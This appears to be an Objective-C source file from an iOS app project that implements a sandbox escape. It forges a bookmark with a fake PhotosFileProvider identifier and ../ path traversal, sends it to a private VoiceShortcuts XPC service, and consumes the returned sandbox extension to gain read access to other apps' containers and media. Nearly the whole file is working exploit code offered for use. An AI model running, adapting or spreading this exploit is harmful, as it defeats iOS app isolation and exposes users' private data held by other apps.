//
//  blob_swap.m
//  ByeTunes
//
//  iOS 17.0-27.3 sandbox escape via PhotosFileProvider path traversal.
//  Ported from blobswap (https://github.com/rooootdev/blobswap) by roooot.
//
//  This program is free software: you can redistribute it and/or modify
//  it under the terms of the GNU General Public License as published by
//  the Free Software Foundation, either version 3 of the License, or
//  (at your option) any later version.
//

#include <dlfcn.h>
#include <stdio.h>
#include <sys/stat.h>
#include <unistd.h>
#include <libkern/OSByteOrder.h>

#import "blob_swap.h"
#import "bookmark.h"

@class FPSandboxingURLWrapper;

@protocol bs_voice_shortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data completion:(void (^)(FPSandboxingURLWrapper *, NSData *, NSError *))reply;
@end

static NSXPCConnection *g_conn;
static id<bs_voice_shortcuts> g_proxy;
static NSData *g_carrier;

void bs_set_carrier(NSData *bookmark) {
    g_carrier = [bookmark copy];
}

static bool bs_connect(void) {
    if (g_proxy) return true;

    dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);
    Protocol *protocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!protocol) return false;

    #pragma clang diagnostic push
    #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    g_conn = [[NSXPCConnection alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:") withObject:@"com.apple.siri.VoiceShortcuts.xpc" withObject:nil];
    #pragma clang diagnostic pop

    if (!g_conn) return false;

    g_conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:protocol];
    g_conn.invalidationHandler = ^{ printf("(bs) xpc conn invalidated\n"); };
    g_conn.interruptionHandler = ^{ printf("(bs) xpc conn interrupted\n"); };

    [g_conn resume];
    g_proxy = [g_conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        printf("(bs) xpc error: %s (%ld)\n", e.domain.UTF8String, (long)e.code);
    }];

    return true;
}

static uint32_t read32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

static uint32_t key_off(NSData *d, NSUInteger header, uint32_t wanted) {
    BOOL ok = true;
    uint32_t toc = read32(d, header, &ok);
    for (int chain = 0; toc && ok && chain < 8; chain++) {
        NSUInteger base = header + toc;
        uint32_t count = read32(d, base + 16, &ok);
        uint32_t next = read32(d, base + 12, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = base + 20 + i * 12;
            uint32_t key = read32(d, e, &ok), off = read32(d, e + 4, &ok);
            if (!ok) break;
            if (key == wanted) return off;
        }
        toc = next;
    }
    return UINT32_MAX;
}

static bool resolve_carrier(NSString **blob) {
    if (!g_carrier.length) return false;

    BOOL ok = true;
    uint32_t header = read32(g_carrier, 12, &ok);
    uint32_t offset = key_off(g_carrier, header, 0x2070);
    if (!ok || offset == UINT32_MAX) return false;

    NSUInteger base = header + offset;
    uint32_t len = read32(g_carrier, base, &ok);
    if (!ok || base + 8 + len > g_carrier.length) return false;

    NSString *id_str = [[NSString alloc] initWithBytes:(const uint8_t *)g_carrier.bytes + base + 8 length:len encoding:NSUTF8StringEncoding];
    NSArray *parts = [id_str componentsSeparatedByString:@"/"];
    if (parts.count < 4) return false;

    if (blob) *blob = parts[1];
    return true;
}

NSData *bs_make_carrier(void) {
    // Build a minimal bookmark containing a 0x2070 record with a fake fp: identifier.
    // The daemon never re-verifies the blob HMAC, so the content is irrelevant.
    //
    // Bookmark format (all uint32 little-endian):
    //   Header:
    //     [0]:   toc_offset  (relative to start of header)
    //     [4]:   total_size
    //     [8]:   flags (0x20000000 = security scope)
    //     [12]:  header_start  (points to where TOC offsets are relative to)
    //
    //   TOC table:
    //     [0]:   size of this table
    //     [4]:   magic = 0xfffffffe
    //     [8]:   table_id
    //     [12]:  next_toc_offset (0 = end)
    //     [16]:  entry_count
    //     [20+]: entry * 12 bytes: [key, offset, padding]
    //
    //   Record:
    //     [0]:   data_length
    //     [4]:   type
    //     [8]:   data (length bytes)
    //     (padded to 4-byte alignment)

    // Fake fp: identifier — blob (32-char base64), provider, domain, item
    NSString *fpid = @"fp:/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA/com.apple.mobileslideshow.PhotosFileProvider//x";
    const char *fpid_utf8 = fpid.UTF8String;
    uint32_t fpid_len = (uint32_t)strlen(fpid_utf8);
    uint32_t record_len = fpid_len;
    uint32_t record_off = 16;        // record starts right after the header (padded)

    // TOC entry for key 0x2070
    uint32_t toc_entry_count = 1;
    uint32_t toc_size = 20 + toc_entry_count * 12;  // 32 bytes

    // Build it
    NSMutableData *carrier = [NSMutableData data];

    // Write helper: append a little-endian uint32
    void (^put32)(uint32_t) = ^(uint32_t v) {
        uint32_t le = OSSwapHostToLittleInt32(v);
        [carrier appendBytes:&le length:4];
    };

    // =============== HEADER (16 bytes) ===============
    uint32_t hdr_start = 16;                 // header starts at offset 16
    put32(hdr_start);                        // [0] total_size placeholder
    put32(0);                                // [4] total_size placeholder
    put32(0x20000000);                       // [8] flags: security-scope
    put32(hdr_start);                        // [12] header_start

    // =============== TOC TABLE ===============
    uint32_t toc_off = (uint32_t)carrier.length;  // right after the header
    uint32_t record_abs_off = hdr_start + record_off;

    put32(toc_size);                         // size
    put32(0xfffffffe);                       // magic
    put32(0);                                // table_id
    put32(0);                                // next = 0 (end)
    put32(toc_entry_count);                  // count = 1

    // Entry 0: key=0x2070, offset=record_abs_off
    put32(0x2070);                           // key
    put32(record_abs_off);                   // offset of the FPID record
    put32(0);                                // padding

    // =============== FPID RECORD ===============
    // Align to 4 bytes
    while (carrier.length % 4) { uint8_t z = 0; [carrier appendBytes:&z length:1]; }

    uint32_t current_off = (uint32_t)carrier.length - hdr_start;
    // If we had padding, update record_off
    if (current_off != record_off) {
        // Fix the TOC entry's offset — but it's already written, so patch it
        record_off = current_off;
        record_abs_off = hdr_start + record_off;
        // Patch the TOC entry offset (at position: header + toc_off + 20 + 4)
        NSRange offsetRange = NSMakeRange(hdr_start + toc_off + 20 + 4, 4);
        uint32_t le = OSSwapHostToLittleInt32(record_abs_off);
        [carrier replaceBytesInRange:offsetRange withBytes:&le length:4];
    }

    put32(record_len);                       // data length
    put32(0x0101);                           // type: string
    [carrier appendBytes:fpid_utf8 length:fpid_len];
    while (carrier.length % 4) { uint8_t z = 0; [carrier appendBytes:&z length:1]; }

    // =============== FIX SIZE ===============
    uint32_t total = (uint32_t)carrier.length;
    uint32_t total_le = OSSwapHostToLittleInt32(total);
    // total_size is at offset 4 in the file (not header-relative)
    [carrier replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total_le length:4];
    // header_start value at offset 0 (toc offset from file start)
    uint32_t toc_file_off = OSSwapHostToLittleInt32(hdr_start + toc_off);
    [carrier replaceBytesInRange:NSMakeRange(0, 4) withBytes:&toc_file_off length:4];

    return [carrier copy];
}

void bs_grant(const char *target_cstr) {
    NSString *target = target_cstr ? [NSString stringWithUTF8String:target_cstr] : nil;
    if (!target.length) target = @"/private/var/mobile/Containers/Data/Application";

    if (!bs_connect()) {
        printf("(bs) failed to connect to VoiceShortcuts\n");
        return;
    }

    // Build the relative traversal item based on target
    NSString *media = @"/private/var/mobile/Media";
    NSString *containers = @"/private/var/mobile/Containers";
    NSString *relative;

    if ([target isEqualToString:media] || [target hasPrefix:[media stringByAppendingString:@"/"]]) {
        NSString *suffix = target.length > media.length ? [target substringFromIndex:media.length] : @"";
        relative = [@"../../../../../Media" stringByAppendingString:suffix];
    } else if ([target hasPrefix:[containers stringByAppendingString:@"/"]]) {
        relative = [@"../../../../" stringByAppendingString:[target substringFromIndex:containers.length + 1]];
    } else if ([target isEqualToString:containers]) {
        relative = @"../../../../Containers";
    } else {
        printf("(bs) rejected target (outside Media/Containers)\n");
        return;
    }

    int before = access(target.fileSystemRepresentation, R_OK);
    printf("(bs) target=%s readable=%s relative=%s\n",
           target.UTF8String, before == 0 ? "true" : "false", relative.UTF8String);

    NSString *blob;
    if (!resolve_carrier(&blob)) {
        printf("(bs) carrier not configured\n");
        return;
    }

    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/com.apple.mobileslideshow.PhotosFileProvider//%@", blob, relative];
    printf("(bs) forged fpid: %s\n", fpid.UTF8String);

    uint8_t *forged_bytes = NULL;
    size_t forged_len = 0;
    if (!bm_replace_fpid(g_carrier.bytes, g_carrier.length, fpid.UTF8String, &forged_bytes, &forged_len)) {
        printf("(bs) forge failed\n");
        return;
    }

    NSData *forged = [NSData dataWithBytes:forged_bytes length:forged_len];
    free(forged_bytes);

    __block FPSandboxingURLWrapper *wrapper;
    __block NSError *reply_err;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);

    [g_proxy resolveBookmarkData:forged completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        wrapper = w;
        reply_err = e;
        dispatch_semaphore_signal(sema);
    }];

    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC))) {
        printf("(bs) resolve timed out\n");
        return;
    }

    if (!wrapper) {
        printf("(bs) resolve returned no wrapper: %s\n", reply_err.localizedDescription.UTF8String);
        return;
    }

    NSString *resolved;
    NSData *scope;
    id wrapper_obj = wrapper;

    @try {
        resolved = [[wrapper_obj valueForKey:@"url"] path];
        scope = [wrapper_obj valueForKey:@"scope"];
    } @catch (NSException *x) {
        printf("(bs) wrapper inspection failed: %s\n", x.reason.UTF8String);
        return;
    }

    printf("(bs) wrapper url=%s scope=%lu\n",
           (resolved ?: @"(nil)").UTF8String, (unsigned long)scope.length);

    if (scope.length) {
        NSMutableData *token = [scope mutableCopy];
        uint8_t nul = 0;
        [token appendBytes:&nul length:1];
        sandbox_extension_consume(token.bytes);
    }

    int after = access(target.fileSystemRepresentation, R_OK);
    printf("(bs) target=%s resolved=%s readable=%s\n",
           target.UTF8String, (resolved ?: @"?").UTF8String, after == 0 ? "true" : "false");
}
